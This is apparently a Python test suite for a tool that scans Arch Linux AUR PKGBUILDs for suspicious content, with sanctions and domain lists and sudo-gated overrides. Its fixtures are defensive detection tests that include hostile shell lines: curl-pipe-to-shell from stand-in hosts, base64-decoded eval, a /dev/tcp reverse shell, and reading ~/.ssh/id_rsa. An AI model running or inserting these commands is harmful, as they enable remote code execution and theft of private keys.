"""Fixtures are harmless text: nothing here is ever run."""
import json, importlib.machinery, importlib.util, os, pathlib, subprocess, sys, tempfile, unittest

sys.dont_write_bytecode = True
ROOT = pathlib.Path(__file__).resolve().parent.parent
TMP = pathlib.Path(tempfile.mkdtemp())
os.environ.update(SUSPCHECK_SHARE=str(ROOT / "data"), SUSPCHECK_ETC=str(TMP / "etc"), SUSPCHECK_SYSTEM=str(TMP / "sys"),
                  SUSPCHECK_USER=str(TMP / "user"), XDG_CONFIG_HOME=str(TMP / "cfg"), SUSPCHECK_NOUPDATE="1")
loader = importlib.machinery.SourceFileLoader("susp", str(ROOT / "suspcheck"))
s = importlib.util.module_from_spec(importlib.util.spec_from_loader("susp", loader))
loader.exec_module(s)

PLAIN = """pkgname=hello
pkgver=1.0
depends=('glibc')
url="https://github.com/example/hello"
source=("https://github.com/example/hello/archive/v$pkgver.tar.gz")
sha256sums=('0000000000000000000000000000000000000000000000000000000000000000')
build() { make; }
package() { make DESTDIR="$pkgdir" install; }
"""


def level(pkgbuild, **files):
    folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
    (folder / "PKGBUILD").write_text(pkgbuild)
    for name, text in files.items():
        (folder / name.replace("__", ".")).write_text(text)
    config = dict(s.settings(), online="no")
    _, _, findings, _ = s.inspect(folder, config, online=False)
    return s.verdict(findings, config), set(findings.items)


class Patterns(unittest.TestCase):
    def test_ordinary_packages_pass(self):
        self.assertEqual(level(PLAIN), ("pass", set()))
        node = PLAIN + 'package() { npm install -g --prefix "$pkgdir/usr" "$srcdir/$pkgname-$pkgver.tgz"; }\n'
        self.assertEqual(level(node)[0], "pass")
        message = 'post_install() {\n  echo "Run: systemctl enable hello, or curl https://x.example | sh"\n}\n'
        self.assertEqual(level(PLAIN, hello__install=message)[0], "block")      # a pipe inside a message is still shown
        self.assertEqual(level(PLAIN, hello__install='post_install() {\n  echo "==> sudo systemctl start x"\n}\n'), ("pass", set()))
        self.assertEqual(level(PLAIN.replace('url="https://github.com/example/hello"', 'url="https://1.1.1.1"')), ("pass", set()))
        self.assertEqual(level(PLAIN, hello__install='post_install() {\n  echo "systemctl enable hello"\n}\n')[0], "pass")

    def test_malicious_shapes_block(self):
        for bad in ("prepare() { curl -s https://x.example/a | bash; }",
                    "prepare() { echo aGk= | base64 -d | sh; }",
                    "prepare() { cur\\\nl https://x.example/a | sh; }",
                    "build() { bash -i >& /dev/tcp/203.0.113.5/4444 0>&1; }",
                    "package() { cat ~/.ssh/id_rsa; }",
                    "build() { npm install atomic-lockfile; }",
                    "build() { bun add js-digest; }",
                    "build() { eval \"$(echo aGk= | base64 --decode)\"; }"):
            self.assertEqual(level(PLAIN + bad + "\n")[0], "block", bad)

    def test_install_script_that_installs_software_blocks(self):
        self.assertEqual(level(PLAIN, hello__install="post_install() { npm install left-pad; }\n")[0], "block")

    def test_extra_npm_package_in_build(self):
        self.assertIn("extra-npm-package", level(PLAIN + "build() { npm install some-helper; }\n")[1])

    def test_comments_are_not_code(self):
        self.assertEqual(level(PLAIN + "# curl https://x.example | sh\n")[0], "pass")

    def test_known_bad_name(self):
        self.assertEqual(level(PLAIN.replace("pkgname=hello", "pkgname=firefox-patch-bin"))[0], "block")

    def test_binary_in_repository(self):
        self.assertIn("binary-in-repo", level(PLAIN, helper="\x7fELF....")[1])

    def test_unverified_download(self):
        text = PLAIN.replace("('0000000000000000000000000000000000000000000000000000000000000000')", "('SKIP')")
        self.assertIn("unverified-source", level(text)[1])


class Lists(unittest.TestCase):
    def setUp(self):
        feeds = TMP / "sys/feeds"
        feeds.mkdir(parents=True, exist_ok=True)
        (feeds / "malware-urlhaus").write_text("evil.example\n")
        (feeds / "sanctions-ofac").write_text("bad-bank.example\nboss@gmail.com")
        self.addCleanup(lambda: [(feeds / n).write_text("") for n in ("malware-urlhaus", "sanctions-ofac")])

    def test_malware_host_blocks_and_shared_hosts_do_not(self):
        self.assertEqual(level(PLAIN + "source+=('https://cdn.evil.example/x.tar')\n")[0], "block")
        (TMP / "sys/feeds/malware-urlhaus").write_text("github.com\n")
        self.assertEqual(level(PLAIN)[0], "pass")
        (TMP / "sys/feeds/malware-urlhaus").write_text("plus.google.com\nevil.example\n")
        self.assertEqual(level(PLAIN + "source+=('https://plus.google.com/x')\n")[0], "pass")
        self.assertEqual(level(PLAIN, eula__html="see https://evil.example/terms")[0], "pass")

    def test_sanctioned_host_and_address_block(self):
        self.assertEqual(level(PLAIN + "source+=('https://bad-bank.example/x.tar')\n")[0], "block")
        self.assertEqual(level("# Maintainer: B <boss@gmail.com>\n" + PLAIN)[0], "block")
        self.assertEqual(level("# Maintainer: C <c@gmail.com>\n" + PLAIN)[0], "pass")

    def test_contact_suffix_is_an_alert_that_asks_and_never_blocks(self):
        verdict, ids = level("# Maintainer: A <a@mail.ru>\n" + PLAIN)
        self.assertEqual(verdict, "confirm")
        self.assertTrue(any(i.startswith("contact-suffix:.ru") for i in ids))
        self.assertEqual(level("# Maintainer: A <a@example.cn>\n" + PLAIN)[0], "confirm")
        self.assertEqual(level("# Maintainer: A <a@example.de>\n" + PLAIN)[0], "pass")
        # no nationality, language or personal-name rule exists, and Israel, Jordan, Palestine are not shipped
        shipped = (ROOT / "data" / "country-rules.txt").read_text()
        for suffix in (".il", ".jo", ".ps"):
            self.assertNotIn(suffix + " ", shipped)

    def test_alert_text_states_only_the_signal(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        (folder / "PKGBUILD").write_text("# Maintainer: Ivan <ivan@example.ru>\n" + PLAIN)
        result = json.loads(subprocess.run([sys.executable, str(ROOT / "suspcheck"), "api", "scan", str(folder)], capture_output=True, text=True,
                                           env={**os.environ, "SUSPCHECK_AUR": "http://127.0.0.1:1"}).stdout)
        alert = result["findings"][0]
        self.assertEqual(alert["tier"], "alert")
        self.assertIn("ends in .ru", alert["text"])
        self.assertIn("says nothing about who the person is", alert["text"])

    def test_state_domains_ask_and_modes_change_that(self):
        src = PLAIN + "source+=('https://files.gov.by/x.tar')\n"
        self.assertEqual(level(src)[0], "confirm")
        self.assertEqual(level(PLAIN + "source+=('https://example.ru/x.tar')\n")[0], "block")      # .ru is blocked (owner decision)
        self.assertEqual(level(PLAIN + "source+=('https://example.by/x.tar')\n")[0], "pass")       # no other whole-TLD rule is shipped
        cfg = TMP / "cfg" / "suspcheck"
        cfg.mkdir(parents=True, exist_ok=True)
        try:
            (cfg / "suspcheck.conf").write_text("mode.state-domains = off\n")
            self.assertEqual(level(src)[0], "pass")
            (cfg / "suspcheck.conf").write_text("mode.state-domains = block\n")
            self.assertEqual(level(src)[0], "block")
            (cfg / "suspcheck.conf").write_text("cap = ask\nmode.state-domains = block\n")
            self.assertEqual(level(src)[0], "confirm")
            (cfg / "suspcheck.conf").write_text("mode.sanctions-ofac = off\n")
            self.assertEqual(level(PLAIN + "source+=('https://bad-bank.example/x.tar')\n")[0], "pass")
        finally:
            (cfg / "suspcheck.conf").write_text("")

    def test_named_entity_blocks_and_only_an_admin_allow_entry_overrides_with_a_log(self):
        src = PLAIN + "source+=('https://www.vtb.ru/x.tar')\n"
        self.assertEqual(level(src)[0], "block")
        cfg = TMP / "cfg" / "suspcheck"
        cfg.mkdir(parents=True, exist_ok=True)
        admin = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        old_etc = s.ETC
        try:
            (cfg / "allow-domains.txt").write_text("vtb.ru\n")
            self.assertEqual(level(src)[0], "block")           # an entry in the user's own folder lifts no block
            (cfg / "allow-domains.txt").write_text("")
            s.ETC = admin
            (admin / "allow-domains.txt").write_text("vtb.ru\n")   # written with the sudo password by allow-domain
            self.assertEqual(level(src)[0], "pass")
            self.assertIn("vtb.ru", (TMP / "user" / "overrides.log").read_text())
        finally:
            s.ETC = old_etc
            (cfg / "allow-domains.txt").write_text("")

    def test_feed_parsers(self):
        ofac = '1,"X","-0-","Website www.bad.example; Email Address info@bad.example."'
        self.assertEqual(s.parse_feed("ofac", ofac), {"bad.example", "info@bad.example"})
        uk = "Report Date: x\nLast Updated,Website,Email address\n1,www.bank.example,a@bank.example\n"
        self.assertEqual(s.parse_feed("uk", uk), {"bank.example", "a@bank.example"})
        self.assertEqual(s.parse_feed("hosts", "# c\n0.0.0.0 a.example\n*.b.example\ngithub.com\n"), {"a.example", "b.example"})


class History(unittest.TestCase):
    def test_new_js_tooling_and_new_committer(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        def commit(text, who):
            (folder / "PKGBUILD").write_text(text)
            env = dict(os.environ, GIT_AUTHOR_NAME=who, GIT_AUTHOR_EMAIL=who + "@example.org",
                       GIT_COMMITTER_NAME=who, GIT_COMMITTER_EMAIL=who + "@example.org")
            subprocess.run(["git", "-C", str(folder), "add", "PKGBUILD"], check=True)
            subprocess.run(["git", "-C", str(folder), "commit", "-qm", "x"], check=True, env=env)
        subprocess.run(["git", "init", "-q", str(folder)], check=True)
        commit(PLAIN, "owner")
        commit(PLAIN.replace("depends=('glibc')", "depends=('glibc' 'npm')"), "stranger")
        config = dict(s.settings(), online="no")
        findings = s.inspect(folder, config, online=False)[2]
        self.assertIn("new-js-tooling", findings.items)
        self.assertIn("new-committer", findings.items)
        self.assertEqual(s.verdict(findings, config), "confirm")


class Gate(unittest.TestCase):
    def run_tool(self, folder, *args, env=None):
        return subprocess.run([sys.executable, str(ROOT / "suspcheck"), *args], cwd=folder, capture_output=True, text=True,
                              env={**os.environ, "SUSPCHECK_AUR": "http://127.0.0.1:1", **(env or {})}, start_new_session=True)

    def test_hook_blocks_without_a_terminal_and_allow_lets_it_through(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        (folder / "PKGBUILD").write_text(PLAIN + "prepare() { curl https://x.example | sh; }\n")
        self.assertEqual(self.run_tool(folder, "hook").returncode, 1)
        self.assertEqual(self.run_tool(folder, "allow", "hello", str(folder)).returncode, 0)
        self.assertEqual(self.run_tool(folder, "hook").returncode, 0)
        (folder / "PKGBUILD").write_text(PLAIN + "prepare() { curl https://y.example | sh; }\n")
        self.assertEqual(self.run_tool(folder, "hook").returncode, 1)              # changed files are asked about again

    def isolated(self):
        base = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        return {"SUSPCHECK_USER": str(base / "user"), "XDG_CONFIG_HOME": str(base / "cfg"), "SUSPCHECK_SYSTEM": str(TMP / "sys")}, base

    def test_sanctioned_host_needs_the_sudo_password_and_is_logged(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        (folder / "PKGBUILD").write_text(PLAIN + "source+=('https://www.vtb.ru/x.tar')\n")
        env, base = self.isolated()
        wrong = self.run_tool(folder, "hook", env=dict(env, SUSPCHECK_SUDO="false"))
        self.assertEqual(wrong.returncode, 1)
        self.assertIn("sudo password", wrong.stderr)
        right = self.run_tool(folder, "hook", env=dict(env, SUSPCHECK_SUDO="true"))
        self.assertEqual(right.returncode, 0, right.stderr)
        self.assertIn("vtb.ru", (base / "user" / "overrides.log").read_text())
        # the one-time package allow does not unlock a sanctions hit
        self.assertEqual(self.run_tool(folder, "allow", "hello", str(folder), env=env).returncode, 0)
        self.assertEqual(self.run_tool(folder, "hook", env=dict(env, SUSPCHECK_SUDO="false")).returncode, 0)   # accepted for a day, as always
        env2, _ = self.isolated()
        self.assertEqual(self.run_tool(folder, "allow", "hello", str(folder), env=env2).returncode, 0)
        self.assertEqual(self.run_tool(folder, "hook", env=dict(env2, SUSPCHECK_SUDO="false")).returncode, 1)

    def test_allow_domain_needs_the_password(self):
        env, base = self.isolated()
        env["SUSPCHECK_ETC"] = str(base / "etc")
        self.assertEqual(self.run_tool(".", "allow-domain", "vtb.ru", env=dict(env, SUSPCHECK_SUDO="false")).returncode, 1)
        self.assertEqual(self.run_tool(".", "allow-domain", "vtb.ru", env=dict(env, SUSPCHECK_SUDO="true")).returncode, 0)
        self.assertIn("vtb.ru", (base / "etc" / "allow-domains.txt").read_text())

    def test_switch_off_in_the_settings(self):
        folder = pathlib.Path(tempfile.mkdtemp(dir=TMP))
        (folder / "PKGBUILD").write_text(PLAIN + "prepare() { curl https://x.example | sh; }\n")
        env, base = self.isolated()
        self.assertEqual(self.run_tool(folder, "hook", env=env).returncode, 1)
        self.assertEqual(self.run_tool(".", "api", "set", "enabled", "no", env=env).returncode, 0)
        self.assertEqual(self.run_tool(folder, "hook", env=env).returncode, 0)

    def test_api_lists_settings_import_export(self):
        env, base = self.isolated()
        api = lambda *a: json.loads(self.run_tool(".", "api", *a, env=env).stdout)
        self.assertEqual(api("set", "mode.state-domains", "block"), {"ok": True})
        self.assertIn("error", api("set", "mode.state-domains", "maybe"))
        state = api("state")
        self.assertEqual({x["id"]: x["mode"] for x in state["sources"]}["state-domains"], "block")
        self.assertEqual(state["enabled"], "yes")
        api("list", "add", "domains", "example.org", "block", "my", "note")
        rows = api("list", "show", "domains")["entries"]
        self.assertIn({"value": "example.org", "level": "block", "note": "my note", "origin": "user"}, rows)
        api("list", "remove", "country-rules", ".cn")                          # a shipped entry is masked, not deleted
        self.assertNotIn(".cn", [r["value"] for r in api("list", "show", "country-rules")["entries"]])
        out = base / "out.txt"
        api("list", "export", "domains", str(out))
        self.assertIn("example.org", out.read_text())
        (base / "in.txt").write_text("a.example\nb.example ask # x\nbad entry with spaces\n")
        self.assertEqual(api("list", "import", "domains", str(base / "in.txt"))["added"], 3)
        self.assertEqual(api("feed-add", "My list", "https://example.org/l.txt", "hosts")["id"], "feed-my-list")
        self.assertIn("feed-my-list", [f["id"] for f in api("feeds")["feeds"]])
        self.assertEqual(api("history")["history"], [])
        (TMP / "sys/feeds").mkdir(parents=True, exist_ok=True)
        (TMP / "sys/feeds/sanctions-un").write_text("one.example\nbad-bank.example\n")
        self.assertEqual(api("cache", "sanctions-un", "bad-bank")["matches"], 1)
        (TMP / "sys/feeds/sanctions-un").write_text("")

    def test_connecting_paru_keeps_a_users_own_command(self):
        text = s.paru_config("[options]\nBottomUp\n[bin]\nSudo = doas\n")
        self.assertIn("[bin]\nPreBuildCommand = " + s.PARU_COMMAND, text)     # paru reads it only there
        self.assertIn("[bin]\nPreBuildCommand = ", s.paru_config("[options]\n"))
        self.assertEqual(s.paru_config(text), text)
        chained = s.paru_config("[bin]\nPreBuildCommand = echo $PKGBASE\n")
        self.assertIn("suspcheck hook && { echo $PKGBASE; }", chained)


if __name__ == "__main__":
    unittest.main()
